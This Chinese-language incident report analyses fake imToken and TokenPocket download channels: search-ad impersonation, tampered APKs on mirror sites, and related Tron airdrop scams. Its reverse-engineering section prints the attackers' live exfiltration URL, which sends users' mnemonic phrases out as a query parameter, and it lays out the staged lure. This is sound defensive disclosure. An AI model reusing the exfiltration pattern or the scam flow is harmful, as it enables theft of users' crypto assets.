# [事件] 仿冒imToken与TokenPocket下载页分发篡改包窃取助记词

* **攻击类型**：移动加密钱包供应链与下载渠道劫持（搜索引擎竞价广告仿冒官网 + 第三方 Android APK 镜像站投递篡改安装包 + 启动界面诱导创建/导入助记词并静默回传窃密）
* **活跃时间与地区**：2021 年 5 月（百度竞价广告仿冒案，2021 年 1—6 月 imToken 累计接获 430 起诈骗报告，同比 2020 年上半年上升 35%）至 2022 年 6 月 3 日—2023 年 4 月（`api.funnel.rocks` 证书签发至 SlowMist 曝光第三方镜像站篡改包事件） · 中国大陆及亚太/全球 Web3 钱包用户 · 2021 年 5 月 29 日单起受害人报告被盗逾 500,000 USDT；SlowMist 另提及历史同类假钱包曾致逾 10,000 名用户损失数百万美元
* **涉事软件与样本**：
  * **被仿冒钱包品牌与包名**：imToken（官方 Google Play 包名 `im.token.app`，2023 年 4 月官方最新版本为 `2.11.3`，官网 `https://token.im/`）、TokenPocket（`https://www.tokenpocket.pro/`）、Mathwallet、MetaMask、TronLink、Bitpie、Trust Wallet
  * **篡改伪造版本与分发渠道**：`apkcombo.com` 镜像下载页（`https://apkcombo.com/downloader/#package=im.token.app`，分发官方确认不存在的虚高版本号 `24.9.11`）、`uptodown` 下载页（`https://imtoken.br.uptodown.com/android`）、百度搜索竞价广告位（搜索结果第 1 至第 3 位均为仿冒下载站点）
  * **窃密回传接口与 C2 域名**：`https://api.funnel.rocks/api/trust?aid=10&wt=1&os=1&key=<助记词>`（`api.funnel.rocks` 最早 SSL/TLS 证书出现于 `2022-06-03`）
  * **伴生链上诱导载体（imToken 披露）**：波场（Tron）链上空投假币（如 `OZBT`、`AAMT`、`FIL` 等）及关联钓鱼 DApp 兑换页面

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：搜索引擎竞价占位与高流量第三方镜像站渗透

* **行为序列与强迫交互**：
  1. **案例 A（百度搜索竞价广告劫持，2021 年 5 月）**：诈骗团伙在百度购买 `imToken`、`Mathwallet`、`TokenPocket` 及 `MetaMask` 等主流钱包品牌搜索关键词与广告位。当用户在百度检索上述钱包名称时，搜索结果第 1 至第 3 位均被仿冒官网或钓鱼下载页占据，诱导用户误以为排名靠前即官方入口。
  2. **案例 B（第三方 Android APK 镜像站投毒，2022 年 6 月—2023 年 4 月）**：针对部分手机缺少 Google Play 服务或网络访问受限的用户群体，攻击者利用 `apkcombo`（SimilarWeb 全球排名 `1,809`、其 Chrome 下载插件用户超 `100,000+`）与审核门槛极低、几乎任何人均可低成本发布应用的 `uptodown` 等第三方站点上架篡改版 `imToken` 安装包。
  3. **案例 C（伴生链上空投引流变体，2021 年）**：攻击者在波场（Tron）网络向目标地址批量空投名为 `OZBT`、`AAMT`、`FIL` 等欺诈代币，并在代币附加信息中诱导持有者前往其仿冒平台兑换为 `TRX`。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 针对第三方镜像站变体，SlowMist 报告指出第三方下载站通常宣称其提供的应用镜像源自 Google Play，并借助虚高版本号（如将不存在的 `24.9.11` 伪装为比官方 `2.11.3` 更新的版本）及同步自 Google Play 的庞大下载量展示来博取用户信任。
> * 针对波场链上空投引流变体，imToken 安全简报指出空投代币所附信息声称用户可在所谓“官方网站”将这些代币兑换为 `TRX`。

#### 阶段 2：假官网与镜像页诱导下载篡改版安装包

* **行为序列与强迫交互**：
  1. **案例 A（2021 年 5 月 29 日受害案例）**：一名受害者在百度搜索 `imToken` 后点击排名前列的仿冒网站链接，按页面指引下载并安装了篡改版假钱包客户端。
  2. **案例 B（`apkcombo` / `uptodown` 下载篡改包）**：用户在 `apkcombo.com/downloader/#package=im.token.app` 或 `imtoken.br.uptodown.com/android` 下载看似包名一致（`im.token.app`）但实为 `24.9.11` 版本的伪造 Android APK 安装包并完成侧载安装。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：假钱包启动界面诱导创建或导入助记词/私钥

* **行为序列与强迫交互**：
  1. 受害者打开篡改版假钱包（如 `apkcombo` 下载的伪造 `24.9.11` 版本或伪装为去中心化钱包的中心化假客户端）后，应用在启动初始化界面呈现与正版高度一致的“创建钱包”或“导入钱包”流程，要求用户输入既有钱包的助记词（mnemonic）或私钥。
  2. 在并发的二维码钓鱼与空投兑换变体中，诈骗分子另诱导持有 `1,000 USDT` 的受害者扫码执行 `1 USDT` 小额转账测试，或诱导其在欺诈平台发起空投代币兑换交易。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：助记词静默上传 C2 与链上资产洗劫

* **行为序列与强迫交互**：
  1. 当受害者在篡改版假钱包启动界面完成创建或导入助记词操作时，客户端在后台立即触发网络请求，将明文助记词及其他敏感数据通过 HTTP GET 参数回传至钓鱼服务器 `api.funnel.rocks`。
  2. 攻击者获取助记词或私钥后，在本地恢复钱包并全额转移资产：2021 年 5 月 29 日曝光的百度假官网案例中，受害人钱包内价值逾 `500,000 USDT` 的代币被全部盗走；而在二维码授权钓鱼案例中，受害者转出 `1 USDT` 后不久，剩余 `999 USDT` 即在无需其再次签名的情况下被转入诈骗地址；在波场假空投兑换案例中，用户发起兑换时实际被诱导将 `TRX`、`USDT` 等资产直接转入诈骗方地址。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **虚高版本号与镜像信任借壳**：SlowMist 对 `apkcombo` 上分发的恶意 `imToken` 安装包核验显示，其包名沿用正版 `im.token.app`，但版本号被篡改为官方确认不存在的 `24.9.11`（同期官网与 Google Play 最新正版仅为 `2.11.3`），利用远高于正版的版本号伪装成“最新版本”，同时借用镜像站从 Google Play 抓取的下载量统计数字掩盖伪造身份。
* **APK 逆向与明文助记词外传接口**：通过对 `apkcombo` 样本（v`24.9.11`）进行 APK 代码逆向与网络抓包分析，确认其在用户创建或导入钱包助记词的启动流程中，调用以下接口将明文助记词作为查询参数 `key` 直接回传至攻击者服务器：

```text
https://api.funnel.rocks/api/trust?aid=10&wt=1&os=1&key=<助记词>
```

* **基础设施时间线溯源**：证书透明度日志检索显示，窃密接口域名 `api.funnel.rocks` 最早的 SSL/TLS 证书签发于 `2022 年 6 月 3 日`，指示该批篡改包窃密基础设施至少自该时间节点起投入活跃运作。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [SlowMist: Investigation and Analysis of Third-party Sources of Fake Web3 Wallets - SlowMist](https://slowmist.medium.com/slowmist-investigation-and-analysis-of-third-party-sources-of-fake-web3-wallets-dfaaf820b804)
  * [Wallet Security Newsletter #1: Fake websites and wallets - imToken](https://token.im/blog/en-us/articles/4402167159449-Wallet-Security-Newsletter-1-Fake-websites-and-wallets-)
